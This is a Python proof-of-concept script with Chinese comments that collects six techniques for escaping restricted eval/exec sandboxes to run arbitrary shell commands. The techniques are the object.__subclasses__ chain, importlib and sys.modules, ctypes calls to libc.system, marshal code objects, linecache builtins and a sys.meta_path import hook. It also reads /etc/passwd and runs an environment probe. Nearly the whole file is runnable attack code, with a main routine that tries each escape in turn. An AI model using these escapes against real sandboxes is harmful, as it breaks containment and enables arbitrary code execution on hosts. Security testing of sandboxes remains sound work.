#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Python eval/exec 沙箱逃逸 PoC 集合
用途: 在受限 Python 执行环境中突破限制实现代码执行
警告: 仅用于授权安全测试
"""

import sys
import os

# ============================================================
# 方法1: __subclasses__() 继承链逃逸
# 经典利用: object.__subclasses__() -> os._wrap_close -> os.system
# 原理: Python 所有类都继承自 object，通过子类列表找到 os._wrap_close
# ============================================================
def method_subclasses(cmd=None):
    """通过 __subclasses__() 获取 os.system 执行权限"""
    print("[*] 方法1: __subclasses__() 继承链")
    target_cmd = cmd or "id && hostname"

    try:
        # 步骤1: 获取 object 的所有子类
        all_classes = object.__subclasses__()
        print(f"[*] 找到 {len(all_classes)} 个子类")

        # 步骤2: 寻找 os._wrap_close 类 (它在 os 模块中且有 __init__ 可利用)
        wrap_close = None
        for cls in all_classes:
            if cls.__name__ == '_wrap_close':
                wrap_close = cls
                break

        if wrap_close is None:
            print("[-] 未找到 _wrap_close 类")
            return None

        print(f"[+] 找到 _wrap_close: {wrap_close}")

        # 步骤3: 通过 _wrap_close.__init__.__globals__ 获取 os.system
        # _wrap_close.__init__ 的全局作用域包含 os 模块的所有函数
        globals_dict = wrap_close.__init__.__globals__
        os_system = globals_dict.get('system')

        if os_system:
            print("[+] 找到 os.system，执行命令...")
            result = os_system(target_cmd)
            print(f"[+] 返回值: {result}")
            return result

        print("[-] 未在 _wrap_close globals 中找到 system 函数")
        return None

    except Exception as e:
        print(f"[-] 方法1失败: {e}")
        return None


# ============================================================
# 方法2: importlib 技巧
# 即使 __import__ 被禁用，仍可通过 importlib 间接导入
# ============================================================
def method_importlib(cmd=None):
    """通过 importlib 绕过 __import__ 限制"""
    print("[*] 方法2: importlib 技巧")
    target_cmd = cmd or "id && hostname"

    try:
        # 策略A: 通过 sys.modules 获取已加载的模块
        if 'os' in sys.modules:
            print("[+] os 模块已在 sys.modules 中")
            os_mod = sys.modules['os']
            result = os_mod.system(target_cmd)
            return result

        # 策略B: 通过 importlib 重新加载
        import importlib
        os_mod = importlib.import_module('os')
        print("[+] 通过 importlib 导入 os 模块")
        result = os_mod.system(target_cmd)
        return result

    except Exception as e:
        print(f"[-] 方法2失败: {e}")

    try:
        # 策略C: 通过 __builtins__ 获取 __import__
        print("[*] 尝试通过 __builtins__ 获取 __import__")
        builtins = type(sys.modules.get('__builtins__', {}))
        if hasattr(sys.modules.get('__builtins__', {}), '__import__'):
            imp_func = sys.modules['__builtins__'].__import__
        elif hasattr(sys.modules.get('__builtins__', {}), '__dict__'):
            imp_func = sys.modules['__builtins__'].__dict__['__import__']
        else:
            print("[-] 无法获取 __import__")
            return None

        os_mod = imp_func('os')
        result = os_mod.system(target_cmd)
        return result

    except Exception as e:
        print(f"[-] 方法2策略C失败: {e}")
        return None


# ============================================================
# 方法3: ctypes 直接调用 libc
# 绕过 Python 层面的限制，直接调用系统 C 库
# ============================================================
def method_ctypes(cmd=None):
    """通过 ctypes 直接调用 libc.system()"""
    print("[*] 方法3: ctypes 直接调用 libc")
    target_cmd = cmd or "id && hostname"

    try:
        import ctypes
        import ctypes.util

        # 查找 libc 路径
        libc_path = ctypes.util.find_library('c')
        if not libc_path:
            # 常见路径回退
            for path in ['/lib/x86_64-linux-gnu/libc.so.6',
                         '/lib64/libc.so.6',
                         '/usr/lib/libc.dylib']:
                if os.path.exists(path):
                    libc_path = path
                    break

        if not libc_path:
            print("[-] 无法找到 libc")
            return None

        print(f"[+] libc 路径: {libc_path}")
        libc = ctypes.CDLL(libc_path)

        # 调用 libc.system()
        cmd_bytes = target_cmd.encode('utf-8')
        result = libc.system(cmd_bytes)
        print(f"[+] 返回值: {result}")
        return result

    except Exception as e:
        print(f"[-] 方法3失败: {e}")
        return None


# ============================================================
# 方法4: marshal + code 对象构造
# 通过 marshal 模块构造并执行任意代码对象
# ============================================================
def method_marshal(cmd=None):
    """通过 marshal 构造代码对象实现逃逸"""
    print("[*] 方法4: marshal + code 对象")
    target_cmd = cmd or "id && hostname"

    try:
        import marshal

        # 构造一段 Python 字节码的代码对象
        # 策略: 创建一个调用 exec 并导入 os 的代码
        source_code = f"import os; os.system('{target_cmd}')"

        # 编译为代码对象
        code_obj = compile(source_code, '<escape>', 'exec')
        print("[+] 代码对象已构造")

        # 使用 marshal 序列化再反序列化 (可绕过某些代码检查)
        marshalled = marshal.dumps(code_obj)
        restored_code = marshal.loads(marshalled)
        print("[+] marshal 序列化/反序列化完成")

        # 执行
        exec(restored_code)
        return 0

    except Exception as e:
        print(f"[-] 方法4失败: {e}")
        return None


# ============================================================
# 方法5: linecache + os 利用链
# 利用 linecache 模块读取文件的副作用和 os 模块交互
# ============================================================
def method_linecache(cmd=None):
    """通过 linecache 模块的副作用进行文件操作和命令执行"""
    print("[*] 方法5: linecache + os 利用链")
    target_cmd = cmd or "id && hostname"

    try:
        import linecache

        # linecache 可以读取任意文件 (在某些沙箱中未被限制)
        # 读取 /etc/passwd 作为能力验证
        lines = linecache.getlines('/etc/passwd')
        if lines:
            print(f"[+] linecache 可读取文件 (读取了 {len(lines)} 行 /etc/passwd)")

        # 通过 linecache 的内部 globals 获取 os 模块
        # linecache 模块内部导入了 os
        linecache_globals = linecache.cache
        print(f"[*] linecache.cache 类型: {type(linecache_globals)}")

        # 尝试从 linecache 的模块命名空间中提取 os
        import types
        if hasattr(linecache, '__builtins__'):
            builtins_dict = linecache.__builtins__
            if isinstance(builtins_dict, dict) and 'exec' in builtins_dict:
                print("[+] 通过 linecache.__builtins__ 获取 exec")
                builtins_dict['exec'](
                    f"import os; os.system('{target_cmd}')"
                )
                return 0

        # 回退: 利用 sys.modules
        if 'os' in sys.modules:
            print("[+] 通过 sys.modules 回退")
            sys.modules['os'].system(target_cmd)
            return 0

        print("[-] linecache 方法未能获取命令执行能力")
        return None

    except Exception as e:
        print(f"[-] 方法5失败: {e}")
        return None


# ============================================================
# 方法6: 利用 __import__ 钩子和 sys.meta_path
# 通过自定义导入器绕过模块限制
# ============================================================
def method_meta_path(cmd=None):
    """通过 sys.meta_path 自定义导入器绕过模块过滤"""
    print("[*] 方法6: sys.meta_path 导入器注入")
    target_cmd = cmd or "id && hostname"

    try:
        class BypassImporter:
            """自定义导入器 - 绕过模块名过滤"""
            def find_module(self, fullname, path=None):
                # 接受所有模块请求
                self.fullname = fullname
                return self

            def load_module(self, fullname):
                import importlib.util
                # 直接使用 importlib 加载，绕过过滤
                spec = importlib.util.find_spec(fullname)
                if spec:
                    mod = importlib.util.module_from_spec(spec)
                    spec.loader.exec_module(mod)
                    sys.modules[fullname] = mod
                    return mod
                raise ImportError(fullname)

        # 注入自定义导入器到 meta_path 开头 (最高优先级)
        sys.meta_path.insert(0, BypassImporter())
        print("[+] BypassImporter 已注入 sys.meta_path")

        # 现在尝试导入 os 并执行
        import os
        result = os.system(target_cmd)
        return result

    except Exception as e:
        print(f"[-] 方法6失败: {e}")
        return None


# ============================================================
# 环境检测: 评估沙箱限制程度
# ============================================================
def detect_environment():
    """检测当前 Python 环境和沙箱限制"""
    print("=== Python 沙箱环境检测 ===")
    print(f"Python 版本: {sys.version}")
    print(f"平台: {sys.platform}")
    print(f"可执行文件: {sys.executable}")
    print(f"PID: {os.getpid()}")
    print(f"UID: {os.getuid()}")

    checks = {}
    # 检测各关键能力
    checks['__import__ 可用'] = callable(__builtins__.__import__ if isinstance(
        __builtins__, dict) else getattr(__builtins__, '__import__', None))
    checks['os 模块已加载'] = 'os' in sys.modules
    checks['sys.modules 可访问'] = hasattr(sys, 'modules')
    checks['__subclasses__ 可用'] = hasattr(object, '__subclasses__')

    for name in ['ctypes', 'importlib', 'marshal', 'linecache']:
        try:
            __import__(name)
            checks[f'{name} 可导入'] = True
        except (ImportError, PermissionError):
            checks[f'{name} 可导入'] = False

    for name, available in checks.items():
        status = 'YES' if available else 'NO (受限)'
        print(f"  {name}: {status}")

    print("===========================\n")
    return checks


# ============================================================
# 主函数: 依次尝试所有逃逸方法
# ============================================================
def main():
    """主入口 - 依次尝试所有方法"""
    cmd = sys.argv[1] if len(sys.argv) > 1 else "id && hostname"

    print("=== Python eval/exec 沙箱逃逸 PoC ===")
    print(f"目标命令: {cmd}\n")

    env = detect_environment()

    methods = [
        ("__subclasses__() 继承链", method_subclasses),
        ("importlib 技巧", method_importlib),
        ("ctypes 直接调用", method_ctypes),
        ("marshal + code 对象", method_marshal),
        ("linecache 利用链", method_linecache),
        ("sys.meta_path 导入器", method_meta_path),
    ]

    for name, fn in methods:
        print(f"\n{'='*50}")
        result = fn(cmd)
        if result is not None and result != -1:
            print(f"\n[SUCCESS] 通过 {name} 成功逃逸!")
            return 0
        print('')

    print("[FAIL] 所有逃逸方法均失败")
    return 1


if __name__ == '__main__':
    sys.exit(main())
